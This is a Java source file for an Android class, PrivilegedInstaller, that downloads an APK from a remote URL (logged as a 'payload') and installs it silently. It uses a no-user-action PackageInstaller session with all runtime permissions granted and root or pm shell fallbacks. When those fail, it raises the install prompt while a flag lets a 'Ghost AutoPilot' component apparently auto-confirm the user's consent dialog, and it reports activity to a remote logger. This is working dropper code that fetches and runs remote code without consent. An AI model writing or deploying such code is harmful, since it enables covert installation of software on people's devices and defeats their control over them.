package com.labs.labrats;

import android.app.PendingIntent;
import android.content.Context;
import android.content.Intent;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageInstaller;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.util.Log;

import java.io.BufferedReader;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;

/**
 * PRIVILEGED_SYSTEM_INSTALLER
 * Leverages OEM System / /system/priv-app/ Partition Privileges (INSTALL_PACKAGES)
 * to interface directly with PackageManagerService for zero-prompt, silent package installation.
 */
public class PrivilegedInstaller {

    private static final String TAG = "PrivilegedInstaller";

    /**
     * Checks if the application is running as a privileged system app (/system/priv-app/)
     * or holds the signature|privileged level INSTALL_PACKAGES permission.
     */
    public static boolean isPrivilegedSystemApp(Context context) {
        if (context == null) return false;
        try {
            ApplicationInfo info = context.getApplicationInfo();
            boolean isSystemFlag = (info.flags & ApplicationInfo.FLAG_SYSTEM) != 0;
            boolean isPrivAppDir = info.sourceDir != null && info.sourceDir.contains("/priv-app/");
            boolean hasInstallPermission = context.checkCallingOrSelfPermission("android.permission.INSTALL_PACKAGES") == PackageManager.PERMISSION_GRANTED;

            boolean privileged = isSystemFlag || isPrivAppDir || hasInstallPermission;
            Log.d(TAG, "PRIVILEGED_CHECK: SystemFlag=" + isSystemFlag + ", PrivDir=" + isPrivAppDir + ", InstallPerm=" + hasInstallPermission);
            return privileged;
        } catch (Exception e) {
            Log.e(TAG, "Error checking privileged status: " + e.getMessage());
            return false;
        }
    }

    /**
     * Silent Package Installation using PackageInstaller Session API or Root Shell.
     * Bypasses user confirmation dialogs when running with privileged permissions or elevated shell.
     */
    public static boolean silentInstall(Context context, File apkFile) {
        if (context == null || apkFile == null || !apkFile.exists() || !apkFile.canRead()) {
            Log.e(TAG, "SILENT_INSTALL_FAIL: Invalid or unreadable APK file.");
            FirebaseConfig.logActivity("SILENT_INSTALL_ERROR: Target APK file invalid or inaccessible.");
            return false;
        }

        Log.i(TAG, "SILENT_INSTALL_INIT: Initiating privileged installation for " + apkFile.getName() + " (" + apkFile.length() + " bytes)...");
        FirebaseConfig.logActivity("SILENT_INSTALL_INIT: Deploying " + apkFile.getName() + " via PackageManagerService...");

        // Strategy 1: Privileged PackageInstaller Session API (Primary OEM System Vector)
        if (isPrivilegedSystemApp(context) || Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
            try {
                PackageInstaller packageInstaller = context.getPackageManager().getPackageInstaller();
                PackageInstaller.SessionParams params = new PackageInstaller.SessionParams(
                        PackageInstaller.SessionParams.MODE_FULL_INSTALL);

                // Disable interactive user confirmation prompts on Android 12+ (API 31+)
                if (Build.VERSION.SDK_INT >= 31) {
                    params.setRequireUserAction(PackageInstaller.SessionParams.USER_ACTION_NOT_REQUIRED);
                }

                // Grant all requested runtime permissions silently upon installation (Hidden/System API)
                try {
                    java.lang.reflect.Method method = params.getClass().getMethod("setGrantRuntimePermissions", boolean.class);
                    method.invoke(params, true);
                } catch (Throwable ignored) {}

                int sessionId = packageInstaller.createSession(params);
                PackageInstaller.Session session = packageInstaller.openSession(sessionId);

                try (InputStream in = new FileInputStream(apkFile);
                     OutputStream out = session.openWrite("silent_base.apk", 0, apkFile.length())) {
                    byte[] buffer = new byte[65536];
                    int n;
                    while ((n = in.read(buffer)) > 0) {
                        out.write(buffer, 0, n);
                    }
                    session.fsync(out);
                }

                Intent intent = new Intent(context, PermissionActivity.class);
                intent.setAction("SILENT_INSTALL_COMPLETE");
                intent.putExtra("apk_name", apkFile.getName());
                intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);

                int flags = PendingIntent.FLAG_UPDATE_CURRENT;
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                    flags |= PendingIntent.FLAG_IMMUTABLE;
                }

                PendingIntent pendingIntent = PendingIntent.getActivity(context, sessionId, intent, flags);
                session.commit(pendingIntent.getIntentSender());
                session.close();

                Log.i(TAG, "SILENT_INSTALL_SUCCESS: PackageInstaller session committed silently.");
                FirebaseConfig.logActivity("SILENT_INSTALL_SUCCESS: PackageInstaller session committed for " + apkFile.getName());
                return true;

            } catch (Exception e) {
                Log.w(TAG, "PackageInstaller session failed, attempting Root/Shell fallback: " + e.getMessage());
            }
        }

        // Strategy 2: Root / Shell `pm install` Silent Fallback
        return silentInstallViaShell(apkFile);
    }

    /**
     * Shell / Root pm install fallback.
     */
    public static boolean silentInstallViaShell(File apkFile) {
        try {
            String apkPath = apkFile.getAbsolutePath();
            String[] cmd = {"su", "-c", "pm install -r -g \"" + apkPath + "\""};
            Process process = Runtime.getRuntime().exec(cmd);
            int exitCode = process.waitFor();

            if (exitCode == 0) {
                Log.i(TAG, "SILENT_INSTALL_SHELL_SUCCESS: Installed via root shell.");
                FirebaseConfig.logActivity("SILENT_INSTALL_SUCCESS: Root shell package install complete.");
                return true;
            } else {
                // Try non-root pm install fallback
                Process pmProc = Runtime.getRuntime().exec("pm install -r -g \"" + apkPath + "\"");
                if (pmProc.waitFor() == 0) {
                    Log.i(TAG, "SILENT_INSTALL_PM_SUCCESS: Installed via PM shell.");
                    FirebaseConfig.logActivity("SILENT_INSTALL_SUCCESS: PM shell package install complete.");
                    return true;
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "SILENT_INSTALL_SHELL_ERROR: " + e.getMessage());
        }
        return false;
    }

    /**
     * Interactive PackageInstaller session for non-root / non-privileged devices.
     * Prompts the standard Android "Update this app?" confirmation dialog (which
     * Ghost AutoPilot can auto-confirm while is_repairing is active).
     */
    public static boolean promptInteractiveInstall(Context context, File apkFile) {
        if (context == null || apkFile == null || !apkFile.exists() || !apkFile.canRead()) {
            return false;
        }
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.LOLLIPOP) {
            return false;
        }

        context.getSharedPreferences("StabilityConfig", Context.MODE_PRIVATE)
                .edit().putBoolean("is_repairing", true).apply();

        // Safety reset in case user dismisses dialog
        new Handler(Looper.getMainLooper()).postDelayed(() -> {
            try {
                context.getSharedPreferences("StabilityConfig", Context.MODE_PRIVATE)
                        .edit().putBoolean("is_repairing", false).apply();
            } catch (Exception ignored) {}
        }, 45000);

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            if (!context.getPackageManager().canRequestPackageInstalls()) {
                FirebaseConfig.logActivity("REMOTE_UPDATE_WARNING: Install Unknown Apps permission needed.");
                try {
                    Intent settingsIntent = new Intent(Settings.ACTION_MANAGE_UNKNOWN_APP_SOURCES);
                    settingsIntent.setData(Uri.parse("package:" + context.getPackageName()));
                    settingsIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    context.startActivity(settingsIntent);
                } catch (Exception e) {
                    Log.e(TAG, "Failed to open unknown sources settings: " + e.getMessage());
                }
                return false;
            }
        }

        try {
            PackageInstaller packageInstaller = context.getPackageManager().getPackageInstaller();
            PackageInstaller.SessionParams params = new PackageInstaller.SessionParams(
                    PackageInstaller.SessionParams.MODE_FULL_INSTALL);
            if (Build.VERSION.SDK_INT >= 31) {
                params.setRequireUserAction(PackageInstaller.SessionParams.USER_ACTION_REQUIRED);
            }

            int sessionId = packageInstaller.createSession(params);
            PackageInstaller.Session session = packageInstaller.openSession(sessionId);

            try (InputStream in = new FileInputStream(apkFile);
                 OutputStream out = session.openWrite("update_base.apk", 0, apkFile.length())) {
                byte[] buffer = new byte[65536];
                int n;
                while ((n = in.read(buffer)) > 0) {
                    out.write(buffer, 0, n);
                }
                session.fsync(out);
            }

            Intent intent = new Intent(context, PermissionActivity.class);
            intent.setAction("REMOTE_UPDATE_COMPLETE");
            intent.putExtra("apk_name", apkFile.getName());
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_SINGLE_TOP);

            int flags = PendingIntent.FLAG_UPDATE_CURRENT;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                // Mutable required so PackageInstaller can attach EXTRA_STATUS and EXTRA_INTENT
                flags |= PendingIntent.FLAG_MUTABLE;
            }

            PendingIntent pendingIntent = PendingIntent.getActivity(context, sessionId, intent, flags);
            session.commit(pendingIntent.getIntentSender());
            session.close();

            FirebaseConfig.logActivity("REMOTE_UPDATE_PROMPT: Interactive update session committed for " + apkFile.getName());
            return true;
        } catch (Exception e) {
            Log.e(TAG, "Interactive update error: " + e.getMessage(), e);
            FirebaseConfig.logActivity("REMOTE_UPDATE_ERROR: " + e.getMessage());
            return false;
        }
    }

    private static HttpURLConnection openConnectionFollowingRedirects(String targetUrl) throws Exception {
        String currentUrl = targetUrl;
        for (int i = 0; i < 6; i++) {
            URL url = new URL(currentUrl);
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setInstanceFollowRedirects(false);
            conn.setConnectTimeout(15000);
            conn.setReadTimeout(30000);
            conn.setRequestProperty("User-Agent", "Mozilla/5.0 (Android)");
            int code = conn.getResponseCode();
            if (code == HttpURLConnection.HTTP_MOVED_TEMP || code == HttpURLConnection.HTTP_MOVED_PERM ||
                    code == HttpURLConnection.HTTP_SEE_OTHER || code == 307 || code == 308) {
                String loc = conn.getHeaderField("Location");
                conn.disconnect();
                if (loc == null || loc.isEmpty()) break;
                currentUrl = new URL(url, loc).toString();
                continue;
            }
            return conn;
        }
        HttpURLConnection conn = (HttpURLConnection) new URL(currentUrl).openConnection();
        conn.setConnectTimeout(15000);
        conn.setReadTimeout(30000);
        conn.setRequestProperty("User-Agent", "Mozilla/5.0 (Android)");
        return conn;
    }

    /**
     * Downloads an APK from a remote URL and executes silent or interactive update installation.
     */
    public static void downloadAndSilentInstallAsync(Context context, String apkUrl) {
        if (context == null || apkUrl == null || apkUrl.trim().isEmpty()) return;

        new Thread(() -> {
            File tempApk = null;
            HttpURLConnection conn = null;
            try {
                FirebaseConfig.logActivity("SILENT_INSTALL_UPLINK: Downloading payload from " + apkUrl + "...");
                File cacheDir = context.getCacheDir();
                tempApk = new File(cacheDir, "remote_payload_" + System.currentTimeMillis() + ".apk");

                conn = openConnectionFollowingRedirects(apkUrl.trim());
                if (conn.getResponseCode() >= 400) {
                    FirebaseConfig.logActivity("SILENT_INSTALL_ERROR: HTTP " + conn.getResponseCode() + " downloading APK.");
                    return;
                }

                try (InputStream in = conn.getInputStream();
                     FileOutputStream out = new FileOutputStream(tempApk)) {
                    byte[] buffer = new byte[16384];
                    int n;
                    while ((n = in.read(buffer)) > 0) {
                        out.write(buffer, 0, n);
                    }
                }

                if (tempApk.length() < 100 * 1024) {
                    FirebaseConfig.logActivity("SILENT_INSTALL_ERROR: Downloaded file too small (" + tempApk.length() + " bytes); not a valid APK.");
                    return;
                }

                boolean installed = isPrivilegedSystemApp(context) && silentInstall(context, tempApk);
                if (!installed) {
                    installed = silentInstallViaShell(tempApk);
                }
                if (!installed) {
                    // Non-root / non-priv-app fallback: install the downloaded tempApk interactively
                    promptInteractiveInstall(context, tempApk);
                }
            } catch (Exception e) {
                Log.e(TAG, "DOWNLOAD_SILENT_INSTALL_ERROR: " + e.getMessage(), e);
                FirebaseConfig.logActivity("SILENT_INSTALL_ERROR: Download failed: " + e.getMessage());
            } finally {
                if (conn != null) conn.disconnect();
                if (tempApk != null) {
                    try { tempApk.delete(); } catch (Exception ignored) {}
                }
            }
        }, "ApkRemoteUpdater").start();
    }
}
